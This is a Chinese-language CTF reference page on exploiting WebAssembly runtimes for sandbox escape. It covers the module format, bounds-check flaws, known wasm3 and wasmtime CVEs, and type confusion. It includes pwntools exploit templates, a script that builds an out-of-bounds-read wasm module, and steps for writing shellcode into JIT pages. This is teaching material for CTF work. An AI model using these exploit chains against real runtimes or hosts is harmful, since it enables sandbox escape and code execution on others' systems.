---
title: CTF Pwn - WebAssembly 运行时与沙箱逃逸
categories: ["pwn"]
topics:
  - wasm binary format
  - linear memory
  - interpreter jit
  - sandbox escape
  - wasm2wat
  - jit page rwx
signals:
  - "\0asm"
  - wasm
  - wat2wasm
  - instance.exports
  - memory.grow
  - call_indirect
  - wasmtime
  - wasm3
load_when: 附件是 .wasm/魔数 \0asm，或给了 wasm 模块 + JS/py runner，需要从线性内存越界打到宿主任意读写或 JIT 页执行 shellcode。
---

# CTF Pwn - WebAssembly 运行时与沙箱逃逸

> **适用版本**: WebAssembly Core Spec 1.0/2.0；wasm3 v0.5.0、wasmtime 0.37–6.0、WAMR、wasmer；wabt 1.0.x
> **最后更新**: 2026-12-04
> **覆盖**: 二进制段结构与 LEB128、线性内存与边界检查、解释器 vs JIT 差异、越界/类型混淆/JIT 页、分析工具链与利用链
> **参考**: WebAssembly spec binary/modules、binary/values、wabt README、CVE-2022-28990、CVE-2023-26489

---

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

---

## 识别与 Triage

**第一信号**：附件前 4 字节是 `00 61 73 6D`（`\0asm`），紧跟版本 `01 00 00 00`；或题面是 `index.js`/`run.py` + `chal.wasm` 两件套；或 host 程序里出现 `wasm_runtime_load`、`wasmtime`、`Instance::new`、`wasm_instantiate`。与 V8 pwn 的区别：wasm 题通常漏洞在**运行时实现**和 host 胶水代码，而不是 JS 引擎。

**5 分钟命令清单**：

```bash
file chal.wasm; xxd chal.wasm | head -3          # 确认 magic + version
wasm-objdump -x chal.wasm | head -60            # 段表、import/export、内存与表大小
wasm2wat chal.wasm -o chal.wat && grep -nE 'call_indirect|memory\.(grow|size)|i32\.load' chal.wat | head
strings -a chal.wasm | head -40                 # import 名暴露 host 函数：read/write/exec/win
python3 - <<'PY'
d=open('chal.wasm','rb').read()
print(d[:8].hex())                               # 0000617301000000 才对
ids=[b for b in d[8:8+2]]
PY
grep -rnE 'wasm_(runtime|instance|module)_|wasmtime|wasmer' run.py index.js 2>/dev/null
cat /proc/sys/vm/mmap_min_addr; uname -m
```

**现象到推断**：

| 现象 | 推断 | 下一步 |
|---|---|---|
| 有 `win`/`system`/`exec` import | host 直接暴露危险函数 | 只需控制参数，找线性内存写原语 |
| 只有 `read`/`write` import | 需自救：越界读到 host 地址 | 先做 AAR，再走 JIT 页 |
| `memory` 段 max 很小、`memory.grow` 被调 | 增长时重分配/搬移，有竞态 | 查 runtime 的 grow 实现 |
| `wasm-interp` 跑正常但 host 崩 | host 胶水代码的边界检查缺失 | 只看 host 侧代码 |
| 依赖 wasm3 且版本 0.5.0 | 解释器栈/堆实现缺陷 | 参考 CVE-2022-28990 |
| 依赖 wasmtime ≤6.0 且 x86_64 | Cranelift 地址折叠溢出 | 参考 CVE-2023-26489 |
| 给了 RWX 段或 `--jit` 选项 | 可写代码页 | 目标转向 shellcode |

## 核心知识点

### 二进制模块结构

`magic = 0x00 0x61 0x73 0x6D`、`version = 0x01 0x00 0x00 0x00`。之后是一串段：**1 字节 section id + u32 长度 + 内容**，同一 id 最多出现一次（custom 段除外）。

| id | 段 | id | 段 |
|---|---|---|---|
| 0 | custom | 7 | export |
| 1 | type | 8 | start |
| 2 | import | 9 | element |
| 3 | function | 10 | code |
| 4 | table | 11 | data |
| 5 | memory | 12 | data count |
| 6 | global | 13 | tag |

标准顺序：type→import→func→table→mem→tag→global→export→start→elem→datacount→code→data。code 段每项 = 长度 + locals（局部变量组数 + 每组 `count+valtype`）+ expr（以 `0x0B` end 收尾）。import = 两个 name（长度+字节）+ externtype；externidx 首字节区分类型：`0x00` func / `0x01` table / `0x02` mem / `0x03` global / `0x04` tag。element 与 data 段首整数是按位标志：bit0 = passive/declarative、bit1 = 显式 tableidx、bit2 = 用 elemtype + 表达式形式。

### LEB128 与非规范编码

所有整数都用 LEB128（signed/unsigned），编码字节数上界 `ceil(N/7)`；**尾部零允许**，`0x03` 与 `0x83 0x00` 都表示 u8=3。这类「合法但非规范」的编码是解析器差异的富矿：不同实现各自限制长度（有的按 5 字节上限截断，有的检查最后字节符号位），超长编码可绕过校验器又被执行器接受。

```python
def uleb(d, p):
    r = s = 0
    while True:
        b = d[p]; p += 1
        r |= (b & 0x7F) << s; s += 7
        if not b & 0x80: return r, p        # 不检查 r 的位宽即漏洞面
```

### 线性内存模型与边界检查

每个 memory 是若干 64KiB 页（`page_size=65536`），`memory.size`/`memory.grow` 以页为单位；grow 可能**重新分配并搬移**底层缓冲。所有 `i32.load/store` 语义为：有效地址 = `i32` 基址 + 立即数偏移（偏移是 u32），检查 `ea + width <= mem_size`，越界即 trap。JIT 常用两种实现：

- **Guard page**：在缓冲区后留一段 `PROT_NONE`（wasmtime 默认 static memory，guard 可达数 GiB），越界直接 SIGSEGV 而非显式比较 —— 便宜但依赖地址计算**绝不溢出 64 位**。
- **显式比较**：解释器每访存都比一次边界，性能差但不易整段绕过。

`i32` 地址在 64 位宿主上必须零扩展后再加偏移。只要 JIT 把这步折叠进 x86 的 `[base + index*8 + disp]`，而索引位宽超 32 位，边界检查就被绕过 —— 这就是 CVE-2023-26489 的本质。

### 解释器与 JIT 的实现差异

| 实现 | 机制 | 典型弱点 |
|---|---|---|
| wasm3 | 字节码解释器，尾调用优化，自管值栈 | 值栈/操作数栈与模块元数据同池存放，越界可改模块结构（CVE-2022-28990：v0.5.0 堆溢出） |
| wasmtime | Cranelift 编译成原生码，pooling/on-demand allocator | 地址模式位宽、跳转表、实例隔离（CVE-2023-26489：x86_64 把 33 位有效地址算成 35 位） |
| WAMR | 可选 fast-interp / AOT / JIT | 解释器栈布局与 `--stack-size` 交互 |
| wasmer | Cranelift/LLVM/Singlepass 多后端 | 后端差异（Singlepass 检查更激进） |

判据：`strings` 里有 `wasm3`/`wamr`/`wasmtime` 版本串，或 `ldd` 看链接库；直接读 `run.py` 的 import 最省事。

### 表、间接调用与类型混淆

`call_indirect` 通过 table 索引函数：先查 `idx < table.size`，再查 `table[idx].type == 期望 functype`，两步都做才算安全。历史漏洞集中在：只查索引不查类型（跨签名调用，参数按槽位重解释）、table 与函数实例共享存储、element 段写入越界改到相邻函数指针。利用形态是「用 A 签名调 B 函数」，把 `i64` 位模式当 `f64`/指针用。CTF 自造题里更常见的是**出题人自己写的 host 只做了其中一步**，读胶水代码比读 spec 更快。

### JIT 代码页与写原语

JIT 运行时需要可执行内存：通常 `mmap(PROT_READ|PROT_WRITE)` 写好再 `mprotect(PROT_READ|PROT_EXEC)`，部分实现（含调试/快速路径）保留 RWX —— **哪些版本留 RWX 必须实测**，`grep rwx /proc/pid/maps` 最直接。一旦拿到宿主任意写，经典链路是：**取某个 wasm 实例已编译函数的代码页地址 → 覆写为 shellcode → 触发该函数调用**。宿主侧对应物是 JS 引擎的 `ArrayBuffer` backing store 泄漏（wasm 实例的 RWX 页地址靠 `addrof`/`fakeobj` 得到），CTF 里若 wasm 运行时自身暴露 code 指针，可跳过 JS 那层。

## 攻击链与解题流程

### Step 1 摸清模块给什么

```bash
wasm-objdump -x chal.wasm | sed -n '1,80p'
wasm2wat chal.wasm -o chal.wat
grep -nE '\(import|\(export|\(memory|\(table' chal.wat
```

关键三问：有没有 memory（没有则漏洞在 host）、export 了哪些函数、import 了哪些宿主能力。有 `(export "mem" (memory 0))` 说明 JS 能直接 `new Uint8Array(instance.exports.mem.buffer)`。

### Step 2 定位漏洞点

```bash
wasm2wat chal.wasm | grep -nE 'i32\.(load|store)(8|16)?\s+offset=[0-9]{4,}'
wasm-objdump -d chal.wasm | grep -nE 'call_indirect'
```

三种最常见形态：立即数偏移巨大（少一次 `ea+width<=size` 检查）、`call_indirect` 前不校验类型、`memory.grow` 后仍用旧基址。若 `.wasm` 干净，转看 host：`read`/`write` 的 length 参数是否直接来自 wasm 传入的 `i32` 而未夹紧。

### Step 3 建立 wasm 侧任意读写

```python
# 假定 host 用 ctypes/ffi 把 wasm 的 iov 直接交给 read/write
from pwn import *
io = process(["./run", "chal.wasm"])
def peek(addr, n):
    io.sendlineafter(b">", b"r %d %d" % (addr, n))     # 走题目自带接口
    return io.recvn(n)
def poke(addr, data):
    io.sendlineafter(b">", b"w %d %d " % (addr, len(data)) + data)
```

判据：读写**线性内存之外**的地址不 trap 且观察到宿主数据（如返回地址、`/proc/self/maps` 里的段内容）。

### Step 4 泄漏宿主基址与栈

```bash
grep -E 'r-xp|rwx' /proc/$(pgrep -f run.py | head -1)/maps
```

优先拿：JIT 代码页（`rwx` 或 `r-xp` 且大小成 MB 的匿名段）、`libc` 基址、栈地址。若只有 AAR 没有 maps 访问，可扫描指针特征：低 12 位为 `0x000`，高字节 `0x00007f`。

### Step 5 写 JIT 页或 ROP

```python
jit = leak_jit_base()
shellcode = asm(shellcraft.cat("/flag"))
poke(jit, shellcode)
call_export("run")        # 触发已编译函数的入口
```

若 RWX 页不可写但可 `mprotect`（host 暴露），或只有栈写原语，则改返回地址做 ROP。判据：执行后能读到 flag 或拿到交互 shell。

### Step 6 收尾验证

```bash
./run chal.wasm < payload.py > out.txt; grep -a 'flag{' out.txt
```

用 `dmesg` 或 `--trace` 确认没有静默 trap；若命中 host 崩溃而非提权，说明写偏了地址。

## 常见变体与绕过

- **只有解释器没有 JIT**：无 RWX 页，改打「值栈上的函数指针 / 返回地址」，或篡改模块在堆上的 `FuncInstance` 结构。
- **`memory.grow` 竞态**：多线程扩展内存时缓冲被搬移，旧指针失效；利用需 `--enable-threads` 且 host 允许多实例共享内存。
- **pooling allocator 隔离**：实例内存连续摆放，一次越界即可跨实例读写其它 challenge 实例（CVE-2023-26489 在 pooling 下更严重）；关掉 `static_memory_maximum_size` 即回到普通映射。
- **guard page 很薄（1 页）**：小步长越界可跳过 guard 落到其他映射，比大 guard 更容易打。
- **WASI 沙箱**：import 只有 `fd_read`/`fd_write`，只能读写已打开的 fd；先看 preopen 目录里有没有 flag。
- **AOT 产物（`.aot`/`.so`）**：漏洞在 AOT 编译器的地址计算或对模块的信任假设上，用 `wasm2c` 对照 C 语义更快。
- **漏洞在 wasm 堆而非宿主**：Emscripten 产物内部是 dlmalloc（无 tcache/fastbin，只有 smallbin/largebin/unsortedbin，unlink 可用）；HackTM CTF Finals 2020 的 Widmanstätten 就是 `strstr` 选条目 + 计数在 short/int 间类型混淆，拿到 off-by-two 后伪造 chunk 改 size → unsortedbin 重叠 → unlink 改 fd 指向 **可写的 data 段**，覆写退出前要执行的硬编码 JS。此路还利用「wasm 32 位地址空间无 ASLR」。
- **符号缺失**：`wasm-strip` 过的模块没有 name 段，`wasm-objdump -x` 全变成索引号，靠段顺序与 type 段签名反推。

## 工具与脚本模板

```bash
apt install -y wabt            # wat2wasm / wasm2wat / wasm-objdump / wasm-interp / wasm-validate
pip install wabt-package       # 无 root 时用
wasm-validate chal.wasm && echo ok
wasm-interp chal.wasm --run-all-exports --trace -V 100 2>&1 | head -50
wasm2c chal.wasm -o chal.c && cc -O1 -o chal_c chal.c wasm-rt-impl.c wasm-rt-mem-impl.c
```

```python
# 手搓一个「越界读」模块：offset 超过页大小，若运行时不检查即泄漏相邻页面
def leb(n):
    out = b""
    while True:
        b = n & 0x7F; n >>= 7
        out += bytes([b | (0x80 if n else 0)])
        if not n: return out
def sleb(n):                                    # i32.const 用有符号 LEB128，别用 struct.pack
    out = b""
    while True:
        b = n & 0x7F; n >>= 7
        if (n == 0 and not b & 0x40) or (n == -1 and b & 0x40):
            return out + bytes([b])
        out += bytes([b | 0x80])
def sec(i, body): return bytes([i]) + leb(len(body)) + body
# type: () -> i32 ; func: 0 ; memory: 1 页
types  = leb(1) + b"\x60\x00\x01\x7f"
funcs  = leb(1) + leb(0)
mems   = leb(1) + b"\x00" + leb(1)             # min=1, 无 max
exports= leb(2) + leb(3) + b"mem" + b"\x02" + leb(0) + leb(4) + b"read" + b"\x00" + leb(0)
# (func (export "read") (result i32) i32.const 0x10000 i32.load)  → 恰好越界
body   = leb(0) + b"\x41" + sleb(0x10000) + b"\x28\x02\x00" + b"\x0b"
code   = leb(1) + leb(len(body)) + body        # 长度必须自己算，写错 wabt 直接报错
open("oob.wasm","wb").write(b"\x00asm\x01\x00\x00\x00" +
    sec(1,types)+sec(3,funcs)+sec(5,mems)+sec(7,exports)+sec(10,code))
```

## 易错点与验证

| 现象 | 原因 | 处理 |
|---|---|---|
| `wasm-objdump` 报 bad section | 段长度或 LEB128 不规范 | 按「id+len」手工对齐，逐段 hexdump |
| `wasm-validate` 失败但题能跑 | 出题人用了非规范编码或私有段 | 以 host 实际解析为准，别追 validator |
| 越界立刻 trap | guard page 或显式比较生效 | 换方向：`call_indirect` 类型混淆或 grow 竞态 |
| 改了线性内存但没效果 | host 用 `wasm_memory_data` 缓存了旧指针 | 先 `memory.grow`/重取指针 |
| JIT 页 `r-xp` 写不进去 | W^X 生效 | 找 mprotect 原语，或改返回地址 |
| import 函数参数被截断 | host 把 `i64` 收成 `int` | 传地址时分两段或走指针 |
| `wasm2wat` 输出缺函数体 | 用了需要 flag 的提案 | 加 `--enable-*`（tail-call/simd/multi-memory） |
| shellcode 长度超函数体 | 覆写越界破坏相邻函数 | 选最大那个已编译函数，或分多次写 |

验证里程碑：模块结构可完整 dump → 越界可控且不 trap → 稳定 AAR → 泄漏 JIT/libc 基址 → 执行流改变 → flag。任一步不稳就不要往下堆。

## 进阶方向

- 读 wasmtime `cranelift/codegen/src/isa/x64/lower/isle` 的 `amode` 折叠规则，理解 `i32` 索引为何必须零扩展到 64 位。
- 读 wasm3 `m3_core.c` 的 `m3_NewRuntime`/`m3_ResizeMemory`，看值栈与堆如何共用区域。
- 对照 [pwn-browser-v8.md](pwn-browser-v8.md) 与 [pwn-browser-jsc.md](pwn-browser-jsc.md)：JS 引擎 pwn 的 addrof/fakeobj 终点同样是 wasm RWX 页，两篇互为参照；静态分析侧看 [reverse-wasm-js.md](reverse-wasm-js.md)。
- 研究 WASI preview2 的 capability 模型，判断「拿到 import 就能为所欲为」在哪些实现上仍成立。
- 关注 6.12+ 的 `memory64` 与 `custom-page-sizes` 提案，地址位宽变化直接改变边界检查的可绕过面。

## 参考来源

- [WebAssembly Core Spec - Binary Format: Modules](https://webassembly.github.io/spec/core/binary/modules.html) — 访问于 2026-12-04
- [WebAssembly Core Spec - Binary Format: Values (LEB128)](https://webassembly.github.io/spec/core/binary/values.html) — 访问于 2026-12-04
- [WebAssembly/wabt README](https://raw.githubusercontent.com/WebAssembly/wabt/main/README.md) — 访问于 2026-12-04
- [CVE-2022-28990 - wasm3 heap overflow (CVE.org record)](https://cveawg.mitre.org/api/cve/CVE-2022-28990) — 访问于 2026-12-04
- [CVE-2023-26489 - wasmtime/Cranelift address overflow (CVE.org record)](https://cveawg.mitre.org/api/cve/CVE-2023-26489) — 访问于 2026-12-04
- [GHSA-ff4p-7xrq-q5r8 - wasmtime linear memory OOB (advisory)](https://github.com/bytecodealliance/wasmtime/security/advisories/GHSA-ff4p-7xrq-q5r8) — 访问于 2026-12-04
- [starctf 2019 oob-v8 writeup](https://project-euphoria.dev/blog/starctf-2019-oob-v8) — 访问于 2026-12-04
- [HackTM CTF Finals 2020 Widmanstätten (wasm pwn)](https://ptr-yudai.hatenablog.com/entry/2020/12/16/005059) — 访问于 2026-12-04